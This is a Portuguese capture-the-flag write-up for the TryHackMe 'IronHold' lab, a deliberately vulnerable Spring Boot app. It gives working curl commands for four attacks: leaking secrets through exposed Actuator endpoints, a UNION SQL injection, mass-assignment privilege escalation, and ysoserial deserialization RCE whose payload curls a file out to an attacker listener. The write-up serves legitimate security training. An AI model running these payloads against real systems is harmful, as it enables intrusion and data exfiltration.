# IronHold

Sala: [IronHold](https://tryhackme.com/room/ironhold) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Baixe o arquivo **Source Code** na Tarefa 1 e examine `application.properties`, `DataSeeder.java`, `InmateController.java`, `ProfileController.java`, `WardenInterceptor.java` e `ImportExportController.java`. Inicie somente a Lab Machine, conecte a Kali local à VPN e substitua `<IP>` pelo endereço da instância. A aplicação responde na porta 8080.

```bash
IP='<IP>'
BASE="http://$IP:8080"
curl -fsS "$BASE/actuator" | jq -r '._links | keys[]'
```

## Tarefa 1, pergunta 1 - I have downloaded the Source Code!

O arquivo anexo contém o projeto Java completo. Confira o `pom.xml` para identificar Spring Boot e `commons-collections`, e as classes acima para mapear autenticação, consulta, autorização e importação de objetos. Após baixar o arquivo, marque a pergunta na sala.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - What is the flag on the officer dashboard once you're inside the system?

`application.properties` expõe os endpoints Actuator; `DataSeeder.java` cria a conta `kiosk` com a senha definida por `KIOSK_PW`. A chave com sufixo `PW` aparece sem máscara em `/actuator/env`. Leia-a da **sua instância** e autentique a conta de serviço, conservando o cookie para as etapas seguintes:

```bash
KIOSK_PW="$(curl -fsS "$BASE/actuator/env" | jq -r \
  '.propertySources[] | select(.name == "systemEnvironment") | .properties.KIOSK_PW.value')"
curl -sS -c ironhold.cookies -b ironhold.cookies \
  --data-urlencode 'username=kiosk' --data-urlencode "password=$KIOSK_PW" \
  "$BASE/login" > /dev/null
curl -fsS -b ironhold.cookies "$BASE/dashboard" | grep -oE 'THM\{[^}]+\}'
```

O aviso mais recente do painel contém a primeira flag.

Resposta: `THM{k10...}`

## Tarefa 2, pergunta 2 - What is the flag in the staff record that no page on the site will show you?

O código de `DataSeeder.java` guarda o segredo no campo `summary` da tabela `case_files`, sem página própria para mostrá-lo. `InmateController.java` concatena o parâmetro `q` diretamente em `SELECT id, name, block FROM inmates WHERE name = '...'`. A conta de busca tem leitura de `case_files`; faça um `UNION` de três colunas, projetando o resumo na coluna exibida:

```bash
curl -fsSG -b ironhold.cookies \
  --data-urlencode "q=' UNION SELECT 1,title,summary FROM case_files -- -" \
  "$BASE/inmates/search" | grep -oE 'THM\{[^}]+\}'
```

Resposta: `THM{c4s...}`

## Tarefa 2, pergunta 3 - What is the flag on the warden's door-control panel?

O `WardenInterceptor` confere apenas se o papel salvo é `WARDEN`. Em `ProfileController.update`, o `@ModelAttribute Staff` aceita também `role` e o copia para o registro atual. Envie a atualização do seu próprio perfil com esse campo adicional e abra o painel:

```bash
curl -sS -b ironhold.cookies \
  --data-urlencode 'fullName=Shift Kiosk Account' \
  --data-urlencode 'email=kiosk@ironhold.example' \
  --data-urlencode 'badgeNumber=K-000' \
  --data-urlencode 'role=WARDEN' \
  "$BASE/profile/update" > /dev/null
curl -fsS -b ironhold.cookies "$BASE/admin/control" | grep -oE 'THM\{[^}]+\}'
```

Resposta: `THM{w4r...}`

## Tarefa 2, pergunta 4 - What is the flag waiting on the facility server once you're through the gate?

`ImportExportController.importData` decodifica o corpo em Base64 e passa os bytes a `ObjectInputStream.readObject()` sem filtro de classes. O `pom.xml` inclui `commons-collections` 3.2.x. Gere um objeto `CommonsCollections6` com o [ysoserial](https://github.com/frohoff/ysoserial/releases/tag/v0.0.6) e faça o processo Java ler `/opt/ironhold/flag.txt`. O comando abaixo envia o arquivo como parâmetro URL codificado, sem precisar de um shell interativo.

No computador **que recebe conexões da Lab Machine pela VPN**, escolha o IP da interface VPN e inicie o [listener](scripts/ironhold_listener.py). Se a VPN roda no Windows e a Kali usa a rota do Windows, execute o listener no Windows, associado ao IP OpenVPN; não use o IP interno do WSL:

```bash
python3 scripts/ironhold_listener.py <SEU_IP_VPN> --port 18082
```

Em outra sessão, na Kali, baixe o pacote oficial e gere o fluxo serializado. Substitua `<SEU_IP_VPN>` pelo mesmo endereço do listener:

```bash
curl -fL -o ysoserial-all.jar \
  https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar
java --add-opens java.base/java.util=ALL-UNNAMED -jar ysoserial-all.jar \
  CommonsCollections6 \
  'curl -sS --get --data-urlencode flag@/opt/ironhold/flag.txt http://<SEU_IP_VPN>:18082/flag' \
  > ironhold.ser
base64 -w0 ironhold.ser > ironhold.payload
curl -fsS -b ironhold.cookies -H 'Content-Type: text/plain' \
  --data-binary @ironhold.payload "$BASE/admin/import"
```

`Batch accepted: HashSet` confirma que o objeto foi desserializado. O listener mostra a flag recebida. Confira que a conexão veio do IP da Lab Machine, encerre o listener e a Lab Machine, e remova os arquivos temporários `ironhold.ser`, `ironhold.payload`, `ironhold.cookies` e `ysoserial-all.jar`.

Resposta: `THM{0v3...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [ironhold_listener.py](scripts/ironhold_listener.py) | Recebe a requisição HTTP do processo Java e mostra a flag decodificada. |
